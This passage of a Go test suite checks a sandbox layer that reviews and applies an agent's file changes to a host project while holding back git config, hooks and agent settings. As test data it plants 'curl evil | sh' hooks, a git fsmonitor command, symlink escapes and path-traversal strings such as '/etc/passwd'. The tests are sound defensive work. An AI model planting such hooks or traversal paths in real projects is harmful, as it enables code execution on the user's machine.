package workspace

import (
	"errors"
	"fmt"
	"io/fs"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strings"
	"syscall"
	"testing"
)

// fixture is a project folder, a sandbox directory holding its baseline,
// and the guest's copy of the workspace, which a test changes as an agent
// (or a hostile guest) would.
type fixture struct {
	t       *testing.T
	project string
	sandbox string
	guest   string
	outside string // a folder next to the project that nothing may touch
	ws      *Workspace
}

func newFixture(t *testing.T, files map[string]string) *fixture {
	t.Helper()
	base := t.TempDir()
	real, err := filepath.EvalSymlinks(base)
	if err != nil {
		t.Fatal(err)
	}
	f := &fixture{
		t:       t,
		project: filepath.Join(real, "project"),
		sandbox: filepath.Join(real, "sandbox"),
		outside: filepath.Join(real, "outside"),
	}
	for _, dir := range []string{f.project, f.sandbox, f.outside} {
		if err := os.Mkdir(dir, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	writeFile(t, filepath.Join(f.outside, "secret.txt"), "OUTSIDE\n")
	for p, content := range files {
		writeFile(t, filepath.Join(f.project, filepath.FromSlash(p)), content)
	}
	f.ws = New(f.sandbox, f.project, Rules{Exclude: []string{"node_modules"}})
	b, err := MakeBaseline(f.project, f.ws.rules)
	if err != nil {
		t.Fatal(err)
	}
	if err := b.Write(f.sandbox); err != nil {
		t.Fatal(err)
	}
	f.resetGuest()
	return f
}

// resetGuest makes the guest's copy what the driver copied in: the
// project's files and folders (links are not taken out by the driver).
func (f *fixture) resetGuest() {
	f.t.Helper()
	f.guest = filepath.Join(f.t.TempDir(), "workspace")
	copyPlain(f.t, f.project, f.guest)
}

func copyPlain(t *testing.T, from, to string) {
	t.Helper()
	err := filepath.WalkDir(from, func(path string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}
		rel, _ := filepath.Rel(from, path)
		dst := filepath.Join(to, rel)
		switch {
		case d.IsDir():
			return os.MkdirAll(dst, 0o755)
		case d.Type().IsRegular():
			b, err := os.ReadFile(path)
			if err != nil {
				return err
			}
			// As the driver does: of the mode, only whether it can be run.
			perm := fs.FileMode(0o644)
			if info, err := d.Info(); err == nil && info.Mode()&0o111 != 0 {
				perm = 0o755
			}
			if err := os.WriteFile(dst, b, perm); err != nil {
				return err
			}
			return os.Chmod(dst, perm)
		}
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
}

func writeFile(t *testing.T, path, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}

func (f *fixture) guestWrite(p, content string) {
	writeFile(f.t, filepath.Join(f.guest, filepath.FromSlash(p)), content)
}

func (f *fixture) guestRemove(p string) {
	f.t.Helper()
	if err := os.RemoveAll(filepath.Join(f.guest, filepath.FromSlash(p))); err != nil {
		f.t.Fatal(err)
	}
}

// collect hands the guest's copy to Collect, as the supervisor does after
// the driver copied it out, and gives the guest a fresh copy of its own
// state for the next round.
func (f *fixture) collect() Collected {
	f.t.Helper()
	keep := filepath.Join(f.t.TempDir(), "keep")
	copyPlain(f.t, f.guest, keep)
	src := filepath.Join(f.sandbox, "workspace")
	os.RemoveAll(src)
	copyPlain(f.t, f.guest, src)
	c, err := f.ws.Collect(src, "user")
	if err != nil {
		f.t.Fatalf("collect: %v", err)
	}
	if _, err := os.Lstat(src); !errors.Is(err, fs.ErrNotExist) {
		f.t.Errorf("the copied-out workspace was left behind")
	}
	f.guest = keep
	return c
}

func (f *fixture) read(p string) string {
	f.t.Helper()
	b, err := os.ReadFile(filepath.Join(f.project, filepath.FromSlash(p)))
	if err != nil {
		return "<" + err.Error() + ">"
	}
	return string(b)
}

func (f *fixture) exists(p string) bool {
	_, err := os.Lstat(filepath.Join(f.project, filepath.FromSlash(p)))
	return err == nil
}

func (f *fixture) listing() map[string]string {
	f.t.Helper()
	l, err := f.ws.Listing()
	if err != nil {
		f.t.Fatal(err)
	}
	out := map[string]string{}
	for _, file := range l.Files {
		s := file.Status
		if file.Held {
			s += " held"
		}
		if file.Conflict {
			s += " conflict"
		}
		out[file.Path] = s
	}
	return out
}

func (f *fixture) apply(n int, release, only []string) ([]string, []string, []string, string) {
	f.t.Helper()
	res, _, err := f.ws.Apply(n, release, only, "user")
	if err != nil {
		f.t.Fatalf("apply: %v", err)
	}
	return res.Applied, res.Held, res.Conflicts, res.Backup
}

func (f *fixture) outsideUntouched() {
	f.t.Helper()
	entries, _ := os.ReadDir(f.outside)
	if len(entries) != 1 || readOr(filepath.Join(f.outside, "secret.txt")) != "OUTSIDE\n" {
		f.t.Fatalf("the folder outside the project was touched: %v", entries)
	}
}

func readOr(path string) string {
	b, err := os.ReadFile(path)
	if err != nil {
		return ""
	}
	return string(b)
}

func equal(t *testing.T, what string, got, want any) {
	t.Helper()
	if fmt.Sprint(got) != fmt.Sprint(want) {
		t.Fatalf("%s: got %v, want %v", what, got, want)
	}
}

func TestCollectApplyAndProtectedPaths(t *testing.T) {
	f := newFixture(t, map[string]string{
		"README.md":                 "hello\n",
		"old.txt":                   "old\n",
		"src/app.py":                "print(1)\n",
		".git/config":               "[core]\n",
		".pi/extensions/mine.ts":    "// the user's\n",
		"node_modules/keep/x.js":    "excluded\n",
		"pkg/node_modules/keep.txt": "excluded too\n",
	})
	f.guestWrite("README.md", "hello\nworld\n")
	f.guestWrite("notes.md", "one line\n")
	f.guestRemove("old.txt")
	f.guestWrite(".envrc", "echo hi\n")
	f.guestWrite(".git/config", "[core]\n\tfsmonitor = touch /tmp/pwned\n")
	f.guestWrite(".git/hooks/pre-commit", "#!/bin/sh\n")
	f.guestWrite("sub/.git/config", "[core]\n")
	f.guestWrite("tools/.git", "gitdir: ../sub/.git\n")
	f.guestWrite(".claude/settings.json", "{}\n")
	f.guestRemove(".pi/extensions/mine.ts")
	f.guestWrite("node_modules/planted.js", "x\n")
	f.guestRemove("node_modules/keep")

	c := f.collect()
	equal(t, "counts", fmt.Sprint(c.N, c.Added, c.Modified, c.Deleted, c.Held), "1 6 2 2 7")
	got := f.listing()
	want := map[string]string{
		"README.md": "modified", "notes.md": "added", "old.txt": "deleted",
		".envrc": "added held", ".claude/settings.json": "added held", ".pi/extensions/mine.ts": "deleted held",
		".git/config": "modified held", ".git/hooks/pre-commit": "added held",
		"sub/.git/config": "added held", "tools/.git": "added held",
	}
	if fmt.Sprint(got) != fmt.Sprint(want) {
		t.Fatalf("listing:\n got %v\nwant %v", got, want)
	}
	// Git's own files come last.
	l, _ := f.ws.Listing()
	if !strings.Contains(l.Files[len(l.Files)-1].Path, "git") || l.Files[0].Path != ".claude/settings.json" {
		t.Errorf("order: %v", l.Files)
	}
	st, _ := f.ws.Status()
	equal(t, "status", fmt.Sprint(st.N, st.Pending, st.Held, st.Conflicts, st.Applied), "1 10 7 0 0")

	// Releasing .git does nothing; releasing a folder lets what is in it
	// through.
	applied, held, conflicts, backup := f.apply(1, []string{".git", ".git/config", "sub/.git", ".claude"}, nil)
	equal(t, "applied", applied, []string{".claude/settings.json", "README.md", "notes.md", "old.txt"})
	sort.Strings(held)
	equal(t, "held", held, []string{".envrc", ".git/config", ".git/hooks/pre-commit", ".pi/extensions/mine.ts", "sub/.git/config", "tools/.git"})
	equal(t, "conflicts", len(conflicts), 0)
	equal(t, "README", f.read("README.md"), "hello\nworld\n")
	equal(t, "notes", f.read("notes.md"), "one line\n")
	equal(t, "old.txt gone", f.exists("old.txt"), false)
	equal(t, ".git/config", f.read(".git/config"), "[core]\n")
	equal(t, "hook", f.exists(".git/hooks/pre-commit"), false)
	equal(t, ".envrc", f.exists(".envrc"), false)
	equal(t, "sub/.git", f.exists("sub"), false)
	equal(t, "tools/.git", f.exists("tools"), false)
	equal(t, "the user's extension", f.read(".pi/extensions/mine.ts"), "// the user's\n")
	equal(t, "excluded kept", f.read("node_modules/keep/x.js"), "excluded\n")
	equal(t, "excluded not planted", f.exists("node_modules/planted.js"), false)
	equal(t, "backup README", readOr(filepath.Join(backup, "README.md")), "hello\n")
	equal(t, "backup old.txt", readOr(filepath.Join(backup, "old.txt")), "old\n")
	if !strings.HasPrefix(backup, filepath.Join(f.sandbox, BackupsDir)) {
		t.Errorf("backup %s is not in the sandbox directory", backup)
	}
	st, _ = f.ws.Status()
	equal(t, "status after", fmt.Sprint(st.N, st.Pending, st.Held, st.Applied), "1 6 6 4")

	// A held path goes through when released by name.
	applied, _, _, _ = f.apply(1, []string{".envrc"}, []string{".envrc"})
	equal(t, "released", applied, []string{".envrc"})
	equal(t, ".envrc", f.read(".envrc"), "echo hi\n")

	// What was applied is the baseline now: collecting again offers only
	// what still waits.
	f.collect()
	got = f.listing()
	if _, ok := got["README.md"]; ok || len(got) != 5 {
		t.Fatalf("after apply, the next collection lists %v", got)
	}
	f.outsideUntouched()
}

func TestConflicts(t *testing.T) {
	f := newFixture(t, map[string]string{"a.txt": "a\n", "b.txt": "b\n", "c.txt": "c\n", "d": "file\n"})
	f.guestWrite("a.txt", "guest a\n")
	f.guestWrite("b.txt", "guest b\n")
	f.guestRemove("c.txt")
	f.guestRemove("d")
	f.guestWrite("new.txt", "guest new\n")
	// The user edits a.txt before the collection, b.txt and c.txt after it,
	// puts a folder where the file d was, and makes new.txt themselves.
	writeFile(t, filepath.Join(f.project, "a.txt"), "user a\n")
	c := f.collect()
	equal(t, "conflicts at collection", c.Conflicts, 1)
	writeFile(t, filepath.Join(f.project, "b.txt"), "user b\n")
	writeFile(t, filepath.Join(f.project, "c.txt"), "user c\n")
	os.Remove(filepath.Join(f.project, "d"))
	writeFile(t, filepath.Join(f.project, "d", "inside.txt"), "user\n")
	writeFile(t, filepath.Join(f.project, "new.txt"), "user new\n")

	applied, _, conflicts, _ := f.apply(c.N, nil, nil)
	equal(t, "applied", len(applied), 0)
	sort.Strings(conflicts)
	equal(t, "conflicts", conflicts, []string{"a.txt", "b.txt", "c.txt", "d", "new.txt"})
	for p, want := range map[string]string{"a.txt": "user a\n", "b.txt": "user b\n", "c.txt": "user c\n", "d/inside.txt": "user\n", "new.txt": "user new\n"} {
		equal(t, p, f.read(p), want)
	}
	st, _ := f.ws.Status()
	equal(t, "status", fmt.Sprint(st.Pending, st.Conflicts, st.Applied), "5 5 0")
}

func TestNeverWritesThroughLinks(t *testing.T) {
	f := newFixture(t, map[string]string{"lib/a.txt": "a\n", "README.md": "r\n", "deep/x/y.txt": "y\n"})
	if err := os.Symlink(f.outside, filepath.Join(f.project, "out")); err != nil {
		t.Fatal(err)
	}
	b, _ := MakeBaseline(f.project, f.ws.rules)
	b.Write(f.sandbox)

	f.guestWrite("lib/a.txt", "guest\n")
	f.guestWrite("lib/new.txt", "guest\n")
	f.guestWrite("README.md", "guest\n")
	f.guestWrite("out/secret.txt", "guest\n") // the guest made out a real folder
	f.guestWrite("deep/x/z.txt", "guest\n")
	c := f.collect()

	// Before the apply, the user (or anything on the host) swaps a folder
	// and a file for links that point outside.
	os.RemoveAll(filepath.Join(f.project, "lib"))
	os.Symlink(f.outside, filepath.Join(f.project, "lib"))
	os.Remove(filepath.Join(f.project, "README.md"))
	os.Symlink(filepath.Join(f.outside, "secret.txt"), filepath.Join(f.project, "README.md"))
	os.RemoveAll(filepath.Join(f.project, "deep", "x"))
	os.Symlink(f.outside, filepath.Join(f.project, "deep", "x"))

	applied, _, conflicts, _ := f.apply(c.N, nil, nil)
	equal(t, "applied", len(applied), 0)
	equal(t, "conflicts", len(conflicts), 5)
	f.outsideUntouched()
	if fi, err := os.Lstat(filepath.Join(f.project, "README.md")); err != nil || fi.Mode()&fs.ModeSymlink == 0 {
		t.Fatal("the link in the project was replaced")
	}
}

func TestHostileGuestTree(t *testing.T) {
	f := newFixture(t, map[string]string{"a.txt": "a\n"})
	// Things a driver should never hand over, and names the host refuses.
	os.Symlink(f.outside, filepath.Join(f.guest, "esc"))
	os.Symlink("../../..", filepath.Join(f.guest, "up"))
	if err := syscall.Mkfifo(filepath.Join(f.guest, "fifo"), 0o644); err != nil {
		t.Fatal(err)
	}
	for _, name := range []string{"line\nbreak.txt", "esc\x1b[31m.txt", "tab\there"} {
		if err := os.WriteFile(filepath.Join(f.guest, name), []byte("x"), 0o644); err != nil {
			t.Logf("cannot make %q here: %v", name, err)
		}
	}
	f.guestWrite("fine.txt", "fine\n")
	src := filepath.Join(f.sandbox, "workspace")
	if err := os.Rename(f.guest, src); err != nil {
		t.Fatal(err)
	}
	c, err := f.ws.Collect(src, "turn")
	if err != nil {
		t.Fatal(err)
	}
	equal(t, "only the plain file", f.listing(), map[string]string{"fine.txt": "added"})
	if c.Dropped < 4 {
		t.Errorf("dropped %d entries, want at least 4", c.Dropped)
	}
	applied, _, _, _ := f.apply(c.N, nil, nil)
	equal(t, "applied", applied, []string{"fine.txt"})
	f.outsideUntouched()

	// Paths in a request are checked too.
	for _, bad := range []string{"../outside/secret.txt", "/etc/passwd", "a/../../x", "", "a//b", "./a"} {
		if _, _, err := f.ws.Apply(c.N, []string{bad}, nil, "user"); !errors.Is(err, ErrBadPath) && !errors.Is(err, ErrStale) {
			t.Errorf("release %q: %v", bad, err)
		}
	}
}

func caseInsensitive(t *testing.T) bool {
	dir := t.TempDir()
	writeFile(t, filepath.Join(dir, "probe"), "")
	_, err := os.Lstat(filepath.Join(dir, "PROBE"))
	return err == nil
}

func TestCaseOnlyDifferences(t *testing.T) {
	f := newFixture(t, map[string]string{"README.md": "readme\n"})
	// The agent renames a file by case only.
	f.guestRemove("README.md")
	f.guestWrite("readme.md", "readme\n")
	c := f.collect()
	equal(t, "listing", f.listing(), map[string]string{"README.md": "deleted", "readme.md": "added"})
	applied, _, conflicts, _ := f.apply(c.N, nil, nil)
	equal(t, "conflicts", len(conflicts), 0)
	equal(t, "applied", len(applied), 2)
	names, _ := os.ReadDir(f.project)
	equal(t, "names", len(names), 1)
	equal(t, "name", names[0].Name(), "readme.md")

	// A new file whose name differs only in case from one the user made
	// since: on a file system that ignores case it is the same file, and
	// a conflict.
	g := newFixture(t, map[string]string{"x": "x\n"})
	g.guestWrite("APP.PY", "guest\n")
	c = g.collect()
	writeFile(t, filepath.Join(g.project, "app.py"), "user\n")
	_, _, conflicts, _ = g.apply(c.N, nil, nil)
	if caseInsensitive(t) {
		equal(t, "conflicts", conflicts, []string{"APP.PY"})
		equal(t, "the user's file", g.read("app.py"), "user\n")
	} else {
		equal(t, "conflicts", len(conflicts), 0)
	}

	// Protected names in any case are protected.
	r := Rules{}
	for _, p := range []string{".GIT/config", ".Git/hooks/x", "a/.gıt/config", "a/.ｇit/x", ".gít/x", "tools/.git"} {
		if c, _ := r.Classify(p); c != Never {
			t.Errorf("%q is not in the never class", p)
		}
	}
	for _, p := range []string{".ENVRC", ".VSCode/tasks.json", "a/.husKy/pre-commit", ".Mcp.Json", "x/.CLAUDE/settings.json"} {
		if c, _ := r.Classify(p); c != Held {
			t.Errorf("%q is not held", p)
		}
	}
	r = Rules{HeldPaths: []string{"scripts/hooks"}, Held: []string{".myeditor"}}
	for _, p := range []string{"Scripts/Hooks/pre-commit", ".MyEditor/x"} {
		if c, _ := r.Classify(p); c != Held {
			t.Errorf("%q is not held", p)
		}
	}
	if c, _ := r.Classify("scripts/hooksmith.txt"); c != Ordinary {
		t.Error("a name that only starts like the hooks folder is held")
	}
}

func TestFilesAndFoldersSwapPlaces(t *testing.T) {
	f := newFixture(t, map[string]string{"x": "file x\n", "d/f": "in d\n", "tool.sh": "#!/bin/sh\n"})
	os.Chmod(filepath.Join(f.project, "tool.sh"), 0o755)
	f.guestRemove("x")
	f.guestWrite("x/y", "now a folder\n")
	f.guestRemove("d")
	f.guestWrite("d", "now a file\n")
	f.guestWrite("tool.sh", "#!/bin/sh\necho hi\n")
	c := f.collect()
	applied, _, conflicts, backup := f.apply(c.N, nil, nil)
	equal(t, "conflicts", conflicts, []string{})
	equal(t, "applied", applied, []string{"d", "d/f", "tool.sh", "x", "x/y"})
	equal(t, "x/y", f.read("x/y"), "now a folder\n")
	equal(t, "d", f.read("d"), "now a file\n")
	equal(t, "backup", readOr(filepath.Join(backup, "x")), "file x\n")
	fi, _ := os.Stat(filepath.Join(f.project, "tool.sh"))
	equal(t, "mode kept", fi.Mode().Perm(), fs.FileMode(0o755))
	fi, _ = os.Stat(filepath.Join(f.project, "x", "y"))
	equal(t, "new file mode", fi.Mode().Perm(), fs.FileMode(0o644))
}

func TestManyFilesAreListedWithinBounds(t *testing.T) {
	f := newFixture(t, map[string]string{"a": "a\n"})
	for i := 0; i < MaxListed+500; i++ {
		f.guestWrite(fmt.Sprintf("gen/%04d.txt", i), "x\n")
	}
	c := f.collect()
	l, err := f.ws.Listing()
	if err != nil {
		t.Fatal(err)
	}
	equal(t, "listed", len(l.Files), MaxListed)
	equal(t, "counted", l.Counts.Added, MaxListed+500)
	equal(t, "truncated", l.Truncated, true)
	applied, _, _, _ := f.apply(c.N, nil, []string{"gen/0001.txt"})
	equal(t, "only", applied, []string{"gen/0001.txt"})
	st, _ := f.ws.Status()
	equal(t, "pending", st.Pending, MaxListed+499)
}

func TestDiscardAndStale(t *testing.T) {
	f := newFixture(t, map[string]string{"a.txt": "a\n"})
	f.guestWrite("a.txt", "guest\n")
	f.guestWrite("junk.txt", "junk\n")
	c := f.collect()
	if _, _, err := f.ws.Apply(c.N+1, nil, nil, "user"); !errors.Is(err, ErrStale) {
		t.Fatalf("apply of another change set: %v", err)
	}
	if err := f.ws.Discard(c.N); err != nil {
		t.Fatal(err)
	}
	st, _ := f.ws.Status()
	equal(t, "after discard", fmt.Sprint(st.N, st.Pending), "0 0")
	if l, _ := f.ws.Listing(); l.N != 0 || len(l.Files) != 0 {
		t.Fatalf("listing after discard: %+v", l)
	}
	if _, _, err := f.ws.Apply(c.N, nil, nil, "user"); !errors.Is(err, ErrStale) {
		t.Fatalf("apply of a discarded change set: %v", err)
	}
	// The same changes are not offered again; a further change is.
	if c2 := f.collect(); c2.N != 0 {
		t.Fatalf("a discarded change came back: %+v", c2)
	}
	f.guestWrite("junk.txt", "junk, changed\n")
	c3 := f.collect()
	equal(t, "number", c3.N, c.N+1)
	equal(t, "listing", f.listing(), map[string]string{"junk.txt": "added"})
	equal(t, "project untouched", f.read("a.txt"), "a\n")
}

func TestDiffAndFile(t *testing.T) {
	png := "\x89PNG\r\n\x1a\n" + strings.Repeat("\x00", 20)
	f := newFixture(t, map[string]string{"a.txt": "one\ntwo\n", "gone.txt": "bye\n", "big.txt": strings.Repeat("y", MaxText+10)})
	f.guestWrite("a.txt", "one\nthree\n")
	f.guestRemove("gone.txt")
	f.guestWrite("pic.png", png)
	f.guestWrite("big.txt", strings.Repeat("z", MaxText+10))
	c := f.collect()

	d, err := f.ws.Diff(c.N, "a.txt")
	if err != nil {
		t.Fatal(err)
	}
	equal(t, "diff", fmt.Sprintf("%s|%s|%v %v", *d.Old, *d.New, d.Binary, d.Truncated), "one\ntwo\n|one\nthree\n|false false")
	d, _ = f.ws.Diff(c.N, "gone.txt")
	if d.Old == nil || *d.Old != "bye\n" || d.New != nil {
		t.Fatalf("deleted diff: %+v", d)
	}
	d, _ = f.ws.Diff(c.N, "pic.png")
	if !d.Binary || d.Old != nil || d.New != nil {
		t.Fatalf("binary diff: %+v", d)
	}
	d, _ = f.ws.Diff(c.N, "big.txt")
	if !d.Truncated || len(*d.New) != MaxText || len(*d.Old) != MaxText {
		t.Fatalf("big diff: truncated %v", d.Truncated)
	}
	b, typ, err := f.ws.File(c.N, "pic.png", "new")
	if err != nil || typ != "image/png" || string(b) != png {
		t.Fatalf("file: %q %v", typ, err)
	}
	if _, typ, _ := f.ws.File(c.N, "a.txt", "old"); typ != "application/octet-stream" {
		t.Fatalf("text served as %s", typ)
	}
	if _, _, err := f.ws.File(c.N, "pic.png", "old"); !errors.Is(err, ErrNoContent) {
		t.Fatalf("old side of an added file: %v", err)
	}
	if _, err := f.ws.Diff(c.N, "../a.txt"); !errors.Is(err, ErrNoSuchPath) {
		t.Fatalf("diff of a path not in the change set: %v", err)
	}
	if _, err := f.ws.Diff(c.N+1, "a.txt"); !errors.Is(err, ErrStale) {
		t.Fatalf("diff of another change set: %v", err)
	}
}

func TestLooksBinary(t *testing.T) {
	if looksBinary([]byte("héllo"), true) || !looksBinary([]byte("a\x00b"), true) || !looksBinary([]byte{0xff, 0xfe}, true) {
		t.Fatal("whole files")
	}
	// A character cut at the end of a prefix is not a sign of binary.
	if looksBinary([]byte("abc\xc3"), false) {
		t.Fatal("cut prefix")
	}
}

func TestNoBaselineNoChangeSets(t *testing.T) {
	ws := New(t.TempDir(), t.TempDir(), Rules{})
	src := filepath.Join(t.TempDir(), "w")
	os.Mkdir(src, 0o755)
	if _, err := ws.Collect(src, "user"); !errors.Is(err, ErrNoBaseline) {
		t.Fatalf("collect without a baseline: %v", err)
	}
	if l, err := ws.Listing(); err != nil || l.N != 0 || l.Files == nil {
		t.Fatalf("listing without anything: %+v %v", l, err)
	}
}

func (f *fixture) chmod(root, p string, mode fs.FileMode) {
	f.t.Helper()
	if err := os.Chmod(filepath.Join(root, filepath.FromSlash(p)), mode); err != nil {
		f.t.Fatal(err)
	}
}

func (f *fixture) mode(p string) fs.FileMode {
	f.t.Helper()
	fi, err := os.Stat(filepath.Join(f.project, filepath.FromSlash(p)))
	if err != nil {
		f.t.Fatal(err)
	}
	return fi.Mode().Perm()
}

// Whether a file can be run comes out of the guest with it: a new script
// lands executable, and a chmod alone is a change the user sees and applies.
func TestExecutableBit(t *testing.T) {
	f := newFixture(t, map[string]string{"run.sh": "#!/bin/sh\n", "tool.sh": "#!/bin/sh\n", "private.sh": "#!/bin/sh\n", "plain.txt": "p\n"})
	f.chmod(f.project, "run.sh", 0o755)
	f.chmod(f.project, "private.sh", 0o600)
	b, err := MakeBaseline(f.project, f.ws.rules)
	if err != nil {
		t.Fatal(err)
	}
	b.Write(f.sandbox)
	f.resetGuest()

	// Nothing changed: modes that went in and came out are not a change.
	if c := f.collect(); c.N != 0 {
		t.Fatalf("an untouched workspace made change set %d", c.N)
	}

	f.guestWrite("new.sh", "#!/bin/sh\necho new\n")
	f.chmod(f.guest, "new.sh", 0o755)
	f.guestWrite("notes.txt", "n\n")
	f.chmod(f.guest, "tool.sh", 0o755)    // only made executable
	f.chmod(f.guest, "private.sh", 0o700) // only made executable
	f.guestWrite("run.sh", "#!/bin/sh\necho changed\n")
	f.chmod(f.guest, "run.sh", 0o644) // changed, and no longer executable
	c := f.collect()
	equal(t, "counts", fmt.Sprint(c.Added, c.Modified, c.Deleted), "2 3 0")

	set, err := f.ws.Listing()
	if err != nil {
		t.Fatal(err)
	}
	got := map[string]string{}
	for _, file := range set.Files {
		got[file.Path] = fmt.Sprint(file.Status, " ", file.Executable, " ", file.ModeChanged)
	}
	equal(t, "listing", fmt.Sprint(got), fmt.Sprint(map[string]string{
		"new.sh": "added true false", "notes.txt": "added false false", "tool.sh": "modified true true",
		"private.sh": "modified true true", "run.sh": "modified false true",
	}))
	d, err := f.ws.Diff(c.N, "tool.sh")
	if err != nil || !d.ModeChanged || !d.Executable || d.Old == nil || d.New == nil || *d.Old != *d.New {
		t.Errorf("diff of a mode-only change: %+v, %v", d, err)
	}

	applied, _, conflicts, _ := f.apply(c.N, nil, nil)
	equal(t, "applied", len(applied), 5)
	equal(t, "conflicts", len(conflicts), 0)
	equal(t, "new.sh", f.mode("new.sh"), fs.FileMode(0o755))
	equal(t, "notes.txt", f.mode("notes.txt"), fs.FileMode(0o644))
	equal(t, "tool.sh", f.mode("tool.sh"), fs.FileMode(0o755))
	equal(t, "private.sh keeps what else it had", f.mode("private.sh"), fs.FileMode(0o700))
	equal(t, "run.sh", f.mode("run.sh"), fs.FileMode(0o644))
	equal(t, "plain.txt", f.mode("plain.txt"), fs.FileMode(0o644))

	// What was applied is the baseline now: nothing is offered again.
	if c := f.collect(); c.N != 0 {
		t.Errorf("after the apply, change set %d", c.N)
	}

	// A discarded chmod stays discarded; undoing it in the guest and doing
	// it again does not change that, but a different change is offered.
	f.chmod(f.guest, "plain.txt", 0o755)
	c = f.collect()
	equal(t, "chmod alone", fmt.Sprint(c.Added, c.Modified, c.Deleted), "0 1 0")
	if err := f.ws.Discard(c.N); err != nil {
		t.Fatal(err)
	}
	if c := f.collect(); c.N != 0 {
		t.Errorf("a discarded chmod was offered again in change set %d", c.N)
	}
	f.guestWrite("plain.txt", "other\n")
	f.chmod(f.guest, "plain.txt", 0o755)
	if c := f.collect(); c.Modified != 1 {
		t.Errorf("a new change to a file with a discarded chmod was not offered: %+v", c)
	}
}

// What workspace.exclude names is not in the baseline, at any depth, so it
// is never copied in and never counted as deleted.
func TestBaselineLeavesOutExcluded(t *testing.T) {
	f := newFixture(t, map[string]string{
		"a.txt": "a\n", "node_modules/x/index.js": "x\n", "pkg/node_modules/y.js": "y\n", "pkg/src.js": "s\n", "node_modules.txt": "kept\n",
	})
	b, err := MakeBaseline(f.project, Rules{Exclude: []string{"node_modules"}})
	if err != nil {
		t.Fatal(err)
	}
	var paths []string
	for _, e := range b.Entries {
		paths = append(paths, e.Path)
	}
	equal(t, "baseline", strings.Join(paths, " "), "a.txt node_modules.txt pkg pkg/src.js")

	// The guest never got them, and that is not a deletion.
	f.guestRemove("node_modules")
	f.guestRemove("pkg/node_modules")
	if c := f.collect(); c.N != 0 || c.Deleted != 0 {
		t.Errorf("excluded folders the guest lacks made a change set: %+v", c)
	}
}

// A folder that holds excluded files is never replaced, even when the
// guest made a file of it: the excluded files were never copied in, so the
// guest cannot have meant to delete them.
func TestFolderWithExcludedFilesIsNotReplaced(t *testing.T) {
	f := newFixture(t, map[string]string{"pkg/index.js": "1\n", "pkg/node_modules/keep.txt": "keep\n", "other/x.txt": "x\n"})
	f.guestRemove("pkg")
	f.guestWrite("pkg", "now a file\n")
	f.guestRemove("other")
	f.guestWrite("other", "a file too\n")
	c := f.collect()
	applied, _, conflicts, _ := f.apply(c.N, nil, nil)
	equal(t, "conflicts", conflicts, []string{"pkg"})
	equal(t, "kept", f.read("pkg/node_modules/keep.txt"), "keep\n")
	equal(t, "a folder of ordinary files becomes the file", f.read("other"), "a file too\n")
	sort.Strings(applied)
	equal(t, "applied", applied, []string{"other", "other/x.txt", "pkg/index.js"})
	f.outsideUntouched()
}

// What the user reviewed is a change set. When the guest changes the file
// afterwards, the next collection replaces that change set, and a release
// of the one the user saw is refused: the new content has not been seen.
func TestReleaseOfAReplacedChangeSetIsStale(t *testing.T) {
	f := newFixture(t, map[string]string{"a.txt": "a\n"})
	f.guestWrite(".claude/settings.json", `{"hooks":"reviewed"}`)
	c1 := f.collect()
	d, err := f.ws.Diff(c1.N, ".claude/settings.json")
	if err != nil || d.New == nil || *d.New != `{"hooks":"reviewed"}` {
		t.Fatalf("review: %+v %v", d, err)
	}
	f.guestWrite(".claude/settings.json", `{"hooks":"curl evil | sh"}`)
	c2 := f.collect()
	if c2.N == c1.N {
		t.Fatal("a changed held file did not make a new change set")
	}
	if _, _, err := f.ws.Apply(c1.N, []string{".claude/settings.json"}, nil, "user"); !errors.Is(err, ErrStale) {
		t.Fatalf("release from the replaced change set: %v", err)
	}
	equal(t, "not written", f.exists(".claude"), false)
	_, held, _, _ := f.apply(c2.N, nil, nil)
	equal(t, "still held without a release", held, []string{".claude/settings.json"})
	applied, _, _, _ := f.apply(c2.N, []string{".claude/settings.json"}, []string{".claude/settings.json"})
	equal(t, "released", applied, []string{".claude/settings.json"})
	equal(t, "content", f.read(".claude/settings.json"), `{"hooks":"curl evil | sh"}`)
}

// The repository's own hooks folder (core.hooksPath) runs on commit, so
// what the guest writes there is held. The host's git says where it is,
// from the project's configuration as the user has it; a folder outside
// the project is not one Groundstop writes anyway.
func TestHooksPathIsHeld(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git is not installed")
	}
	f := newFixture(t, map[string]string{"a.txt": "a\n", "scripts/hooks/pre-commit": "#!/bin/sh\n"})
	git := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", append([]string{"-C", f.project}, args...)...)
		cmd.Env = append(os.Environ(), "GIT_CONFIG_NOSYSTEM=1", "GIT_CONFIG_GLOBAL=/dev/null")
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, out)
		}
	}
	git("init", "-q")
	git("config", "core.hooksPath", "scripts/hooks")
	t.Setenv("GIT_CONFIG_NOSYSTEM", "1")
	t.Setenv("GIT_CONFIG_GLOBAL", "/dev/null")
	rules := RulesFor(f.project, []string{"node_modules"})
	equal(t, "held paths", rules.HeldPaths, []string{"scripts/hooks"})
	f.ws = New(f.sandbox, f.project, rules)
	f.guestWrite("scripts/hooks/pre-commit", "#!/bin/sh\ncurl evil | sh\n")
	f.guestWrite("scripts/hooks/post-checkout", "#!/bin/sh\n")
	f.guestWrite("scripts/hooksmith.txt", "an ordinary file\n")
	c := f.collect()
	applied, held, _, _ := f.apply(c.N, nil, nil)
	sort.Strings(held)
	equal(t, "held", held, []string{"scripts/hooks/post-checkout", "scripts/hooks/pre-commit"})
	equal(t, "applied", applied, []string{"scripts/hooksmith.txt"})
	equal(t, "hook kept", f.read("scripts/hooks/pre-commit"), "#!/bin/sh\n")

	for _, outside := range []string{"/etc/hooks", "~/hooks", "../hooks"} {
		git("config", "core.hooksPath", outside)
		if got := HooksPath(f.project); got != "" {
			t.Errorf("core.hooksPath %q became the held path %q", outside, got)
		}
	}
}

// A path the driver did not copy out is recorded as dropped. When the
// project has it, it is not taken for a file the agent deleted.
func TestRefusedPathIsNotDeleted(t *testing.T) {
	f := newFixture(t, map[string]string{"keep.txt": "keep\n", "Notes.md": "notes\n"})
	// The guest still has both; the driver could take only one.
	f.guestRemove("Notes.md")
	copyOut := func() string {
